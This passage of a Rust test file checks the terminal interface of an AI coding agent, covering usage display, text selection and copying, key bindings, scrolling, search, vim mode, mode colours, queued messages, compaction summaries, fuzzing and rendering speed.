            one("b", "a", "Read the tests", 220),
        ],
        under: 2,
        below: took(12, 4_200, 160_000, 5_000),
        ..Spending::default()
    }
}

#[test]
fn what_was_used() {
    let mut t = T::new();
    t.size = (76, 40);
    let spending = Box::new(spending());
    t.on(Event::Spending { spending });
    t.check("usage");
    t.size = (40, 40);
    t.check("usage in a narrow window");
}

#[test]
fn what_the_session_and_a_turn_took_shows_unless_it_is_not_wanted() {
    let mut t = T::new();
    let used = spending().turn.talk;
    let turn = "m1".to_owned();
    t.all([
        Event::User { text: "go".into() },
        Event::Answer {
            text: "Done.".into(),
        },
        Event::Spent { turn, used },
    ]);
    assert!(
        t.rows().iter().any(|r| r.trim() == "1.84 credits"),
        "{:#?}",
        t.rows()
    );
    // There is none in the bottom line before anything was spent, and no zero.
    assert!(!t.rows().last().unwrap().contains("credits"));
    t.on(Event::Usage {
        millicredits: 0,
        requests: 5,
        untold: 5,
        context: 12_300,
        limit: 200_000,
        compact_at: 160_000,
        input: 61_000,
        output: 2_100,
        cached: 0,
    });
    let last = |t: &mut T| t.rows().join("\n");
    assert!(
        last(&mut t).contains("61k in, 2.1k out"),
        "{}",
        last(&mut t)
    );
    t.set("show_credits", "false");
    let rows = last(&mut t);
    assert!(
        !rows.contains("credits") && !rows.contains("61k in"),
        "{rows}"
    );
}

#[test]
fn text_is_selected_with_its_wrapped_lines_whole() {
    let mut t = T::new();
    t.size = (30, 20);
    t.all([
        Event::User { text: "go".into() },
        Event::Answer {
            text: "one two three four five six seven eight nine ten\n\n    code  here".into(),
        },
    ]);
    let (a, b) = (t.row_with("one two"), t.row_with("code  here"));
    t.mouse(MouseEventKind::Down(MouseButton::Left), 0, a);
    t.mouse(MouseEventKind::Drag(MouseButton::Left), 29, b);
    t.check("a selection");
    t.mouse(MouseEventKind::Up(MouseButton::Left), 29, b);
    assert_eq!(
        t.copied,
        ["one two three four five six seven eight nine ten\n\ncode  here"]
    );
    // A plain click copies nothing.
    t.click(3, a);
    assert_eq!(t.copied.len(), 1);
    t.ctrl('y');
    assert!(t.copied[1].starts_with("one two"));
}

#[test]
fn keys_known_from_shells_and_from_other_programs_of_this_kind() {
    let mut t = T::new();
    // ? shows the keys, and the next key goes on.
    t.write("?");
    t.check("the keys");
    t.write("?");
    assert_eq!((t.s.shows_keys, t.s.editor.text()), (false, ""));
    t.write("?");
    t.write("why?");
    assert_eq!((t.s.shows_keys, t.s.editor.text()), (false, "why?"));
    // Ctrl-S sets it aside for another message, and brings it back.
    t.ctrl('s');
    assert_eq!(t.s.editor.text(), "");
    t.write("first");
    t.ctrl('s');
    assert_eq!(t.s.editor.text(), "why?");
    t.ctrl('s');
    assert_eq!(t.s.editor.text(), "first");
    // What is cut comes back with Ctrl-Y.
    t.write(" second");
    t.ctrl('w');
    t.ctrl('u');
    assert_eq!(t.s.editor.text(), "");
    t.ctrl('y');
    assert_eq!(t.s.editor.text(), "first ");
    assert!(t.copied.is_empty());
    // Esc twice and Ctrl-C empty the box, and Up finds what was there.
    t.press(KeyCode::Esc);
    assert_eq!(t.s.editor.text(), "first ");
    t.press(KeyCode::Esc);
    assert_eq!(t.s.editor.text(), "");
    t.write("third");
    t.ctrl('c');
    t.press(KeyCode::Up);
    assert_eq!(t.s.editor.text(), "third");
    t.press(KeyCode::Up);
    assert_eq!(t.s.editor.text(), "first");
    t.ctrl('n');
    assert_eq!(t.s.editor.text(), "third");
    t.ctrl('c');
    // Ctrl-R goes on through what it lists.
    t.ctrl('r');
    t.ctrl('r');
    t.press(KeyCode::Enter);
    assert_eq!(t.s.editor.text(), "first");
    t.ctrl('x');
    let e = KeyEvent::new(KeyCode::Char('e'), KeyModifiers::CONTROL);
    assert_eq!(t.s.key(e), Act::Edit);
    t.ctrl('c');
    // Ctrl-T opens the thoughts.
    a_task(&mut t);
    t.ctrl('t');
    t.row_with("The total is computed in cart.rs.");
    t.ctrl('t');
    t.row_with("Looking at the cart …");
}

const LEFT: MouseButton = MouseButton::Left;

/// Presses the button on `col`, `row` as often as `times` says, and lets go.
fn tap(t: &mut T, col: u16, row: u16, times: usize) {
    t.s.chat.now += 1000;
    for _ in 0..times {
        t.s.chat.now += 90;
        t.click(col, row);
    }
}

#[test]
fn words_and_lines_are_picked_with_more_clicks() {
    let mut t = T::new();
    t.size = (30, 20);
    t.on(Event::Answer {
        text: "See /home/me/shop/src/some/deeply/nested/cart.rs:12. It holds \"the total\", and more words."
            .into(),
    });
    let row = t.row_with("/home/me");
    tap(&mut t, 9, row, 2);
    assert_eq!(
        t.copied.pop().unwrap(),
        "/home/me/shop/src/some/deeply/nested/cart.rs:12"
    );
    let row = t.row_with("the total");
    let col = t.rows()[row as usize].find("total").unwrap() as u16;
    tap(&mut t, col, row, 2);
    assert_eq!(t.copied.pop().unwrap(), "total");
    tap(&mut t, col, row, 3);
    assert!(t.copied.pop().unwrap().ends_with("and more words."));
    // Going on with the button down takes whole words.
    t.s.chat.now += 1000;
    t.click(col, row);
    t.mouse(MouseEventKind::Down(LEFT), col, row);
    t.mouse(MouseEventKind::Drag(LEFT), col + 14, row);
    t.mouse(MouseEventKind::Up(LEFT), col + 14, row);
    assert_eq!(t.copied.pop().unwrap(), "total\", and more");
    // Two presses far apart are two clicks.
    t.copied.clear();
    tap(&mut t, col, row, 1);
    tap(&mut t, col, row, 1);
    assert!(t.copied.is_empty());
}

#[test]
fn a_copy_is_what_was_written() {
    let text = "Some words that go on over more than one line, 日本語のテキストも, and 👩‍💻 too.\n\n- one item that is longer than the window is wide\n  1. one below it\n\n```rust\nfn main() {\n    let a  =  1;      // blanks that are kept where it is wrapped\n\n    done();\n}\n```\n\n> said by another, which takes two lines at least";
    for width in [24, 31, 44, 90] {
        let mut t = T::new();
        t.size = (width, 60);
        t.on(Event::User { text: "go".into() });
        t.on(Event::Answer { text: text.into() });
        let from = t.row_with("Some words");
        t.mouse(MouseEventKind::Down(LEFT), 0, from);
        t.mouse(MouseEventKind::Drag(LEFT), width - 1, 55);
        t.mouse(MouseEventKind::Up(LEFT), width - 1, 55);
        let want = "Some words that go on over more than one line, 日本語のテキストも, and 👩‍💻 too.\n\n• one item that is longer than the window is wide\n  1. one below it\n\nfn main() {\n    let a  =  1;      // blanks that are kept where it is wrapped\n\n    done();\n}\n\nsaid by another, which takes two lines at least";
        assert_eq!(t.copied.pop().unwrap(), want, "at {width}");
    }
}

fn numbered(n: usize) -> String {
    let lines: Vec<_> = (1..=n).map(|i| format!("Line {i} of it.")).collect();
    lines.join("\n\n")
}

#[test]
fn selecting_goes_on_past_the_edges() {
    let mut t = T::new();
    t.on(Event::Answer {
        text: numbered(400),
    });
    t.draw();
    let page = t.s.page as u16;
    // From the end up to the first line, with the pointer held at the top.
    let last = t.row_with("Line 400 ");
    t.mouse(MouseEventKind::Down(LEFT), 71, last);
    t.mouse(MouseEventKind::Drag(LEFT), 0, 0);
    let mut turns = 0;
    while t.s.top > 0 {
        assert!(t.s.creeping());
        t.s.chat.now += 60;
        t.draw();
        turns += 1;
    }
    assert!(turns < 600);
    t.mouse(MouseEventKind::Up(LEFT), 0, 0);
    let all = t.copied.pop().unwrap();
    assert!(all.ends_with(&numbered(400)), "{}", &all[..200]);
    // And down with the wheel, the button held.
    let first = t.row_with("Line 1 ");
    t.mouse(MouseEventKind::Down(LEFT), 0, first);
    for _ in 0..400 {
        t.mouse(MouseEventKind::ScrollDown, 71, page - 1);
    }
    t.mouse(MouseEventKind::Up(LEFT), 71, page - 1);
    assert_eq!(t.copied.pop().unwrap(), numbered(400));
}

#[test]
fn text_holds_still_while_it_is_selected() {
    let mut t = T::new();
    let mut text = numbered(60);
    t.on(Event::Delta { text: text.clone() });
    let row = t.row_with("Line 53 ");
    t.mouse(MouseEventKind::Down(LEFT), 2, row);
    for i in 61..90 {
        let more = format!("\n\nLine {i} of it.");
        text.push_str(&more);
        t.on(Event::Delta { text: more });
        assert_eq!(t.row_with("Line 53 "), row);
    }
    t.mouse(MouseEventKind::Drag(LEFT), 71, row + 4);
    t.on(Event::Answer { text });
    t.mouse(MouseEventKind::Up(LEFT), 71, row + 4);
    assert_eq!(
        t.copied.pop().unwrap(),
        "Line 53 of it.\n\nLine 54 of it.\n\nLine 55 of it."
    );
    // Then it goes along with what is written again.
    t.row_with("Line 89 ");
    assert_eq!(t.s.up, 0);
}

#[test]
fn what_is_read_stays_when_something_above_or_the_width_changes() {
    let mut t = T::new();
    t.on(Event::ToolStart {
        id: "g".into(),
        tool: "agent".into(),
        args: "Look around".into(),
    });
    for i in 0..4 {
        t.by("g", bash(&format!("s{i}"), "rg -n total src"));
    }
    t.on(Event::Answer { text: numbered(80) });
    t.draw();
    t.s.scroll(60, true);
    let row = t.row_with("Line 45 ");
    // The sub-agent's lines fold away once it is done.
    t.on(end("g", true, "Done.\nagent done, 4 commands", 9));
    assert_eq!(t.row_with("Line 45 "), row);
    let top = t.rows()[0].clone();
    for width in [40, 100, 60, 72] {
        t.size.0 = width;
        t.draw();
    }
    assert_eq!(t.rows()[0], top);
    // The message box growing covers lines at the bottom and moves none.
    let row = t.row_with("Line 45 ");
    t.s.paste("a\nb\nc\nd");
    assert_eq!(t.row_with("Line 45 "), row);
}

#[test]
fn what_is_read_stays_in_view_while_more_comes() {
    let mut t = T::new();
    let text: Vec<_> = (0..60).map(|i| format!("Line {i} of it.\n")).collect();
    t.on(Event::Answer {
        text: text.join("\n"),
    });
    t.draw();
    t.mouse(MouseEventKind::ScrollUp, 3, 3);
    let before = t.rows()[..10].to_vec();
    for i in 0..5 {
        t.on(Event::Delta {
            text: format!("More {i}\n\n"),
        });
        assert_eq!(t.rows()[..10], before);
    }
    t.row_with("new text below");
    t.press(KeyCode::End);
    t.row_with("More 4");
    assert_eq!(t.s.up, 0);
    // What is too long for the window begins at its top, and goes back to where it was.
    t.on(bash("a", "seq 40"));
    let out: Vec<_> = (1..=40).map(|i| i.to_string()).collect();
    t.on(end("a", true, &format!("{}\nexit 0", out.join("\n")), 1));
    let row = t.row_with("$ seq 40");
    t.click(4, row);
    assert_eq!(t.row_with("$ seq 40"), 0);
    t.click(4, 0);
    assert_eq!(t.row_with("$ seq 40"), row);
}

#[test]
fn a_search_marks_what_it_finds() {
    let mut t = T::new();
    a_task(&mut t);
    t.say("/find case_3");
    // It is in the folded part of the output, which opens.
    let row = t.row_with("case_30");
    let marked = |t: &mut T, row| {
        let b = t.draw();
        (0..72)
            .filter(|x| {
                b[(*x, row)]
                    .modifier
                    .contains(ratatui_core::style::Modifier::REVERSED)
            })
            .count()
    };
    assert_eq!(marked(&mut t, row), 6);
    t.ctrl('f');
    let row = t.row_with("case_3 ");
    assert_eq!(marked(&mut t, row), 6);
}

#[test]
fn long_texts_are_written_in_the_box() {
    let mut t = T::new();
    t.write("one");
    t.key(KeyCode::Enter, KeyModifiers::SHIFT);
    t.write("two\\");
    t.press(KeyCode::Enter);
    t.s.paste(
        "three\r\nfour five six seven eight nine ten eleven twelve thirteen fourteen fifteen",
    );
    t.check("a long message");
    t.press(KeyCode::Enter);
    let text = t.asked.last().unwrap().1["text"]
        .as_str()
        .unwrap()
        .to_owned();
    assert!(text.starts_with("one\ntwo\nthree\nfour five") && t.s.editor.is_empty());
}

/// Presses keys, clicks and lets things happen at random, and only asks that nothing breaks.
#[test]
fn nothing_breaks_it() {
    let mut seed = 42_u64;
    let mut next = move |n: u64| {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        seed % n
    };
    let keys = [
        KeyCode::Up,
        KeyCode::Down,
        KeyCode::Left,
        KeyCode::Right,
        KeyCode::Enter,
        KeyCode::Tab,
        KeyCode::Esc,
        KeyCode::Backspace,
        KeyCode::PageUp,
        KeyCode::PageDown,
        KeyCode::End,
        KeyCode::Home,
        KeyCode::BackTab,
        KeyCode::Delete,
    ];
    let texts = [
        "/",
        "@",
        "y",
        "a",
        "日本",
        "/find a",
        "/settings",
        "/help",
        "x\ny",
        " ",
        "👩‍💻",
        "/copy code",
        "/fork",
    ];
    for round in 0..12 {
        let mut t = T::new();
        for step in 0..500_u64 {
            t.s.chat.now += next(400);
            match next(24) {
                0..6 => t.press(keys[next(keys.len() as u64) as usize]),
                6 | 7 => t.s.paste(texts[next(texts.len() as u64) as usize]),
                8 | 9 => {
                    let all = "oyfrkuwpqb";
                    let c = all.as_bytes()[next(all.len() as u64) as usize] as char;
                    t.ctrl(c);
                }
                10 | 11 => {
                    let (x, y) = (next(80) as u16, next(30) as u16);
                    let kind = match next(5) {
                        0 => MouseEventKind::Down(MouseButton::Left),
                        1 => MouseEventKind::Drag(MouseButton::Left),
                        2 => MouseEventKind::Up(MouseButton::Left),
                        3 => MouseEventKind::ScrollUp,
                        _ => MouseEventKind::ScrollDown,
                    };
                    t.mouse(kind, x, y);
                }
                12 => t.size = (1 + next(100) as u16, 1 + next(40) as u16),
                13 => t.on(Event::Busy),
                14 => t.on(Event::Idle {
                    aborted: next(2) == 0,
                }),
                15 | 16 => t.on(Event::Delta {
                    text: "some **bold\n\n```\nx\n- a | b\n".into(),
                }),
                17 => t.on(Event::User {
                    text: "do it".into(),
                }),
                18 => t.on(bash(&format!("c{step}"), "ls\n\tx\u{1b}[31m")),
                19 => t.on(end(
                    &format!("c{}", step.saturating_sub(next(9))),
                    next(2) == 0,
                    "a\nb\nexit 0",
                    5000,
                )),
                20 => t.on(Event::Permission {
                    id: format!("q{step}"),
                    call: format!("c{}", step.saturating_sub(1)),
                    tool: "bash".into(),
                    detail: "ls 日本語 ".repeat(next(90) as usize),
                    why: "why".into(),
                    suggest: vec!["bash(ls:*)".into()],
                    edits: false,
                }),
                21 => t.on(Event::Settled {
                    id: format!("q{}", step.saturating_sub(next(9))),
                    allowed: true,
                }),
                22 => t.on(Event::Models {
                    failed: String::new(),
                    more: false,
                    list: vec![ModelInfo {
                        id: "m".into(),
                        ..ModelInfo::default()
                    }],
                }),
                _ => t.on(Event::Compacted {
                    before: 9,
                    after: 1,
                    summary: "# s".into(),
                    n: step % 2,
                    used: Tally::default(),
                }),
            }
            t.serve();
            t.draw();
            assert!(
                t.size.0 < 10 || t.size.1 < 6 || t.s.up <= t.s.total,
                "round {round} step {step}"
            );
        }
    }
}

#[test]
fn a_summary_is_told_of_in_a_few_lines_and_read_when_it_is_opened() {
    let mut t = T::new();
    let label = "lets make the game gang";
    let text = "<overview>\nA Snake game in the terminal.\n</overview>\n\n<history>\n1. The user asked to make the game work.\n   - Read `main.blood`.\n\n2. The user asked for tests.\n</history>\n\n<next_steps>\nNothing is open.\n</next_steps>\n\n<checkpoint_title>Snake fixed and verified</checkpoint_title>";
    t.on(Event::Pill {
        id: "a3f9c2".into(),
        label: label.into(),
        before: 35_500,
        after: 900,
        text: text.into(),
        n: 1,
        used: Tally {
            requests: 1,
            nano: 1_230_000_000,
            ..Tally::default()
        },
        place: None,
    });
    t.on(Event::Answer {
        text: "What next?".into(),
    });
    t.check("a compaction");
    t.write("/session checkpoints");
    t.press(KeyCode::Enter);
    let one = |n, text: &str| Checkpoint {
        n,
        label: label.into(),
        text: text.into(),
        before: 35_500 * n,
    };
    t.on(Event::Checkpoints {
        list: vec![one(1, text), one(2, "Only words.")],
    });
    t.check("the checkpoints of a session");
    t.press(KeyCode::Down);
    t.press(KeyCode::Enter);
    t.on(Event::Checkpoints {
        list: vec![one(1, text), one(2, "Only words.")],
    });
    t.check("a checkpoint");
    // Scrolled up to the line that stands for it, what was said before is there again.
    let mut t = T::new();
    t.on(Event::Pill {
        id: "a3f9c2".into(),
        label: label.into(),
        before: 35_500,
        after: 900,
        text: text.into(),
        n: 1,
        used: Tally::default(),
        place: None,
    });
    for i in 0..9 {
        t.on(Event::User {
            text: format!("question {i}"),
        });
    }
    t.draw();
    let up = |t: &mut T| t.mouse(MouseEventKind::ScrollUp, 9, 9);
    let asks = |t: &T| {
        { t.asked.iter() }
            .filter(|a| a.0 == "session.read_pill")
            .count()
    };
    assert_eq!(asks(&t), 0);
    // It is asked for a little before that line comes into view.
    up(&mut t);
    assert_eq!(asks(&t), 1);
    for _ in 0..20 {
        up(&mut t);
    }
    assert_eq!(asks(&t), 1);
    let before = t.rows();
    let said = |i| Event::Answer {
        text: format!("line {i}"),
    };
    t.on(Event::PillRead {
        id: "a3f9c2".into(),
        events: (0..40).map(said).collect(),
    });
    t.draw();
    // What was in view stays there, but for the line.
    let note = |rows: &[String]| rows.iter().position(|r| r.contains("Compaction completed"));
    assert_eq!(note(&before), note(&t.rows()));
    assert!(!t.s.fresh, "nothing new came below it");
    assert!(
        t.rows().iter().any(|r| r.contains("line 39")),
        "{:#?}",
        t.rows()
    );
}

#[test]
fn the_message_box_takes_vims_keys_where_they_are_wanted() {
    let mut t = T::new();
    let settings = SettingsView {
        path: String::new(),
        settings: vec![setting("editor_mode", "vim", "")],
    };
    let ask = Ask::Settings { show: false };
    t.s.chat
        .answered(ask, Ok(serde_json::to_value(settings).unwrap()));
    t.write("one two");
    t.press(KeyCode::Esc);
    t.s.status = Some("on main, 2 changed".into());
    t.check("vim's normal mode, and a status line of the user's own");
    t.write("0dw");
    assert_eq!(t.s.editor.text(), "two");
    // What is sent leaves it ready for the next message.
    t.press(KeyCode::Enter);
    t.write("next");
    assert_eq!(t.s.editor.text(), "next");
    // An empty box in normal mode still answers a question.
    t.press(KeyCode::Esc);
    t.write("dd");
    t.on(Event::Permission {
        id: "p".into(),
        call: String::new(),
        tool: "bash".into(),
        detail: "rm x".into(),
        why: String::new(),
        suggest: vec![],
        edits: false,
    });
    t.draw();
    t.s.chat.now += 5000;
    t.press(KeyCode::Char('1'));
    assert!(
        t.asked.iter().any(|(m, _)| m == "session.answer"),
        "{:?}",
        t.asked
    );
}

/// The line at the left of the message box and the name of the mode tell how the session works.
#[test]
fn the_message_box_has_the_color_of_the_mode() {
    use ratatui_core::style::Color;
    let mut t = T::new();
    let look = |t: &mut T, mode, permissions| {
        t.on(Event::Mode { mode, permissions });
        t.s.chat.now += 10_000;
        let b = t.draw();
        let (edge, name) = (&b[(0, 21)], &b[(2, 23)]);
        assert_eq!(edge.symbol(), "┃");
        assert_eq!((b[(0, 20)].fg, b[(0, 22)].fg), (edge.fg, edge.fg));
        (edge.fg, name.fg, name.symbol().to_owned())
    };
    let purple = Color::Indexed(141);
    let got = look(&mut t, AgentMode::Chat, Permissions::Ask);
    assert_eq!(got, (Color::Indexed(251), Color::Reset, "C".into()));
    let got = look(&mut t, AgentMode::Plan, Permissions::Edits);
    assert_eq!(got, (Color::Indexed(111), Color::Indexed(111), "P".into()));
    let got = look(&mut t, AgentMode::Autopilot, Permissions::Ask);
    assert_eq!(got, (purple, purple, "A".into()));
    // That everything runs comes before all else.
    let got = look(&mut t, AgentMode::Autopilot, Permissions::All);
    assert_eq!(got, (Color::Indexed(215), purple, "A".into()));
    // A command of one's own has a color of its own in every mode.
    t.write("!make");
    let own = Color::Indexed(116);
    let got = look(&mut t, AgentMode::Autopilot, Permissions::All);
    assert_eq!(got, (own, own, "S".into()));
    assert!(t.rows()[23].starts_with("  Shell · EVERYTHING RUNS"));
    t.press(KeyCode::Esc);
    t.ctrl('u');
    look(&mut t, AgentMode::Autopilot, Permissions::All);
    // Without colors the words tell it, and nothing is drawn where the box would be shaded.
    t.s.theme = Theme::plain();
    let rows = t.rows();
    assert_eq!(rows[20..23], ["╻", "┃", "╹"]);
    assert!(
        rows[23].starts_with("  Autopilot · EVERYTHING RUNS"),
        "{rows:?}"
    );
}

#[test]
fn what_waits_and_where_it_runs_stand_over_the_message_box() {
    let mut t = T::new();
    t.s.chat.host = "box".into();
    t.on(Event::Title {
        text: "Fix the cart".into(),
    });
    t.on(Event::Goal {
        text: "all tests pass".into(),
        state: GoalState::On,
        turns: 0,
        why: String::new(),
    });
    let over = |t: &mut T| {
        let y = t.size.1 as usize - 5;
        t.rows()[y].clone()
    };
    let row = over(&mut t);
    assert!(row.starts_with("  ~/shop · Fix the cart  "), "{row}");
    assert!(row.ends_with("goal, turn 1 · on box"), "{row}");
    // The title goes first in a narrow window, and then the machine.
    t.size.0 = 34;
    assert_eq!(over(&mut t), "  ~/shop    goal, turn 1 · on box");
    t.size.0 = 22;
    assert_eq!(over(&mut t), "  ~/sh…  goal, turn 1");
    // A low window has no half lines around the box, and all else.
    t.size = (60, 12);
    let rows = t.rows();
    assert!(rows[9].starts_with("  ~/shop"), "{rows:#?}");
    assert_eq!(rows[10], "┃");
    assert!(rows[11].starts_with("  Chat · Asks first"), "{rows:#?}");
}

#[test]
fn what_waits_is_sent_now_or_taken_back_by_key_and_click() {
    let mut t = T::new();
    let last = |t: &mut T| {
        std::mem::take(&mut t.asked)
            .pop()
            .map(|a| a.0)
            .unwrap_or_default()
    };
    let one = |id, text: &str, what| Queued {
        id,
        text: text.into(),
        what,
        comes: false,
    };
    t.on(Event::Busy);
    t.on(Event::Queue {
        list: vec![
            one(
                1,
                "make it blue\nand round\n\nand small\nand so on",
                Waits::Step,
            ),
            one(2, "/compact the colors", Waits::Command),
            one(
                3,
                "/model deep low",
                Waits::Model {
                    model: "deep".into(),
                    effort: "low".into(),
                },
            ),
        ],
        held: false,
    });
    t.check("messages, a command and a model wait");
    t.asked.clear();
    t.key(KeyCode::Char('m'), KeyModifiers::ALT);
    assert_eq!(last(&mut t), "session.force");
    t.key(KeyCode::Enter, KeyModifiers::CONTROL);
    assert_eq!(last(&mut t), "session.force");
    t.key(KeyCode::Char('x'), KeyModifiers::CONTROL);
    t.key(KeyCode::Char('s'), KeyModifiers::CONTROL);
    assert_eq!(last(&mut t), "session.force");
    // Option-M types this letter on a Mac. With something typed it stays one.
    t.press(KeyCode::Char('µ'));
    assert_eq!((last(&mut t), t.s.editor.text()), (String::new(), "µ"));
    t.press(KeyCode::Backspace);
    t.s.mac = true;
    t.press(KeyCode::Char('µ'));
    assert_eq!(
        (last(&mut t).as_str(), t.s.editor.text()),
        ("session.force", "")
    );
    for before in ["5", "5 "] {
        t.write(before);
        t.press(KeyCode::Char('µ'));
        let typed = format!("{before}µ");
        assert_eq!((last(&mut t).as_str(), t.s.editor.text()), ("", &*typed));
        t.key(KeyCode::Char('u'), KeyModifiers::CONTROL);
    }
    t.write("stop that");
    t.press(KeyCode::Char('µ'));
    let asked = std::mem::take(&mut t.asked);
    assert_eq!(asked[0].0, "session.prompt");
    assert_eq!(asked[1].0, "session.force");
    let all = t.rows().join("\n");
    assert!(all.contains("Option-M sends now"), "{all}");
    t.key(KeyCode::Char('u'), KeyModifiers::CONTROL);
    t.s.mac = false;
    t.press(KeyCode::Up);
    assert_eq!(last(&mut t), "session.take_back");
    let row = t
        .rows()
        .iter()
        .position(|r| r.contains("/compact"))
        .unwrap();
    t.click(10, row as u16);
    let (method, params) = &t.asked[0];
    assert_eq!(
        (method.as_str(), &params["id"]),
        ("session.take_back", &json!(2))
    );
}

/// What was sent while the agent waits for another one for minutes.
#[test]
fn messages_wait_for_a_sub_agent() {
    let mut t = T::new();
    t.on(Event::Busy);
    t.on(Event::ToolStart {
        id: "1".into(),
        tool: "agent".into(),
        args: "Find the Snake game and play it.".into(),
    });
    t.on(Event::Queue {
        list: vec![Queued {
            id: 1,
            text: "notice how the game is not being played?\nok".into(),
            what: Waits::Step,
            comes: false,
        }],
        held: false,
    });
    t.check("messages wait for a sub-agent");
    t.size.0 = 50;
    t.check("messages wait for a sub-agent, narrow");
}

#[test]
fn a_change_that_waits_says_so() {
    let mut t = T::new();
    let last = |t: &mut T| t.rows().pop().unwrap();
    t.s.chat.next.model = Some("deep".into());
    let row = last(&mut t);
    assert!(row.ends_with(" · gpt-x high → deep, queued"), "{row}");
    t.s.chat.next.effort = Some("low".into());
    let row = last(&mut t);
    assert!(row.ends_with("gpt-x high → deep low, queued"), "{row}");
    // It is told also where there is no room for all.
    t.size.0 = 56;
    let row = last(&mut t);
    assert!(row.ends_with("  gpt-x high → deep low, queued"), "{row}");
    t.size.0 = 90;
    t.s.chat.next = Next {
        effort: Some("low".into()),
        mode: Some(AgentMode::Plan),
        permissions: Some(Permissions::Edits),
        ..Next::default()
    };
    assert_eq!(
        last(&mut t),
        "  Chat → Plan, queued · Asks first → Edits run, queued     gpt-x high → gpt-x low, queued"
    );
}

/// The best of several tries, since other programs run here too.
fn fastest(mut f: impl FnMut()) -> std::time::Duration {
    let tries = (0..30).map(|_| {
        let from = std::time::Instant::now();
        f();
        from.elapsed()
    });
    tries.min().unwrap()
}

#[test]
fn a_piece_of_a_long_answer_costs_no_more_than_one_of_a_short() {
    let answer = |paragraphs: usize| {
        let mut t = T::new();
        let text = "Some **words** about `it`, and then a few more of them.\n\n";
        t.on(Event::Delta {
            text: text.repeat(paragraphs),
        });
        t.draw();
        t
    };
    let piece = |t: &mut T| {
        fastest(|| {
            t.on(Event::Delta {
                text: "more ".into(),
            });
            t.draw();
        })
    };
    let (short, long) = (piece(&mut answer(20)), piece(&mut answer(4000)));
    assert!(long < short * 6, "{short:?} and {long:?}");
}

#[test]
fn a_long_paragraph_is_laid_out_once_over() {
    let lay = |n: usize| {
        let text = "see `this` and **that** ".repeat(n);
        fastest(|| {
            crate::markdown::markdown(&text, 80);
        })
    };
    let (short, long) = (lay(500), lay(16_000));
    assert!(long < short * 250, "{short:?} and {long:?}");
}

/// What the window takes in a session of a thousand turns, each with its limit. `cargo test
/// --release -p cheaphand-tui -- --nocapture a_long_session` tells the numbers.
#[test]
fn a_long_session_stays_quick() {
    const SLOWER: u32 = if cfg!(debug_assertions) { 30 } else { 1 };
    let mut t = T::new();
    t.size = (120, 50);
    let turns = if SLOWER > 1 { 300 } else { 1000 };
    let mut slow = Vec::new();
    // The one in the middle counts, so that a pause of the machine's doesn't.
    let mut timed = |name: &str, most: f64, n: u32, f: &mut dyn FnMut(u32)| {
        let mut all: Vec<_> = (0..n)
            .map(|i| {
                let from = std::time::Instant::now();
                f(i);
                from.elapsed()
            })
            .collect();
        all.sort_unstable();
        let (is, most) = (
            all[all.len() / 2],
            std::time::Duration::from_secs_f64(most / 1000.) * SLOWER,
        );
        println!("{name:<40} {is:>10.1?}   at most {most:?}");
        if is > most {
            slow.push(format!("{name}: {is:?}"));
        }
    };
    timed("adding a turn", 1.5, turns, &mut |i| {
        t.s.chat.now += 10;
        t.on(Event::User {
            text: format!("Turn {i}: fix the cart"),
        });
        t.on(bash(&format!("c{i}"), "cargo test --workspace"));
        t.on(end(
            &format!("c{i}"),
            true,
            &"a line of output\n".repeat(60),
            900,
        ));
        t.on(Event::Answer {
            text: "Fixed **it** in `cart.rs`.\n\n- one\n- two\n\n```rust\nlet x = 1;\n```\n"
                .repeat(4),
        });
        t.draw();
    });
    timed("drawing", 1., 200, &mut |_| {
        t.draw();
    });
    timed("a piece of a long answer", 2., 1000, &mut |i| {
        t.on(Event::Delta {
            text: if i % 40 == 0 {
                ".\n\nAnd ".into()
            } else {
                "more `words` ".into()
            },
        });
        t.draw();
    });
    let line = |i: u32| format!("    let total{i}: u32 = Cart::sum(\"{i}\"); // {i}\n");
    timed("a line of a long piece of code", 2., 1000, &mut |i| {
        let text = if i == 0 {
            "\n\n```rust\n".into()
        } else {
            line(i)
        };
        t.on(Event::Delta { text });
        t.draw();
    });
    timed("a line of output", 2., 500, &mut |i| {
        if i == 0 {
            t.on(bash("long", "make"));
        }
        t.on(Event::ToolOutput {
            id: "long".into(),
            text: format!("{i} compiling something\n"),
        });
        t.draw();
    });
    timed("a key", 1.5, 200, &mut |_| t.press(KeyCode::Char('x')));
    timed("a step of the wheel", 1.5, 400, &mut |i| {
        let up = i < 200;
        let kind = [MouseEventKind::ScrollDown, MouseEventKind::ScrollUp][usize::from(up)];
        t.mouse(kind, 3, 3);
        t.draw();
    });
    let bottom = t.s.page as u16 - 1;
    t.mouse(MouseEventKind::Down(LEFT), 3, bottom);
    timed("a step of selecting up to the top", 3., 400, &mut |_| {
        t.s.chat.now += 60;
        t.mouse(MouseEventKind::Drag(LEFT), 3, 0);
        t.draw();
    });
    timed("letting go of all that", 300., 1, &mut |_| {
        t.mouse(MouseEventKind::Up(LEFT), 3, 0);
    });
    // Every second time closes it, which is quicker.
    timed("opening everything", 300., 6, &mut |_| t.ctrl('o'));
    timed("another width", 200., 7, &mut |i| {
        t.size.0 = 100 + i as u16;
        t.draw();
    });
    timed("looking for a word", 100., 5, &mut |_| {
        t.say("/find cart.rs");
        t.draw();
    });
    let file: String = (0..100_000).map(line).collect();
    let mut t = T::new();
    t.size = (120, 50);
    timed("opening a file of 100,000 lines", 180., 7, &mut |i| {
        let id = format!("read{i}");
        t.on(Event::ToolStart {
            id: id.clone(),
            tool: "read".into(),
            args: "src/cart.rs".into(),
        });
        t.on(end(&id, true, &file, 9));
        t.ctrl('o');
        t.ctrl('o');
    });
    timed("a step of the wheel in it", 1.5, 100, &mut |_| {
        t.mouse(MouseEventKind::ScrollUp, 3, 3);
        t.draw();
    });
    assert!(slow.is_empty(), "{slow:?}");
}

#[test]
fn what_is_open_closes_from_anywhere_in_it() {
    let mut t = T::new();
    t.on(bash("a", "cat long.txt"));
    let long: String = (0..80).map(|n| format!("row {n}\n")).collect();
    t.on(end("a", true, &long, 9));
    t.on(Event::Answer {
        text: "It is long.".into(),
    });
    let first = |t: &mut T| {
        t.rows()
            .join("\n")
            .lines()
            .next()
            .unwrap_or_default()
            .to_owned()
    };
    let open = |t: &mut T| {
        t.s.fold(t.s.chat.entries.len() - 2);
        t.s.up = 20;
        t.rows().join("\n");
    };
    // Its first line stands over the rest, and a press on it folds that.
    open(&mut t);
    let head = first(&mut t);
    assert!(
        head.contains("$ cat long.txt") && head.contains("Esc closes"),
        "{head}"
    );
    t.mouse(MouseEventKind::Down(LEFT), 5, 0);
    t.mouse(MouseEventKind::Up(LEFT), 5, 0);
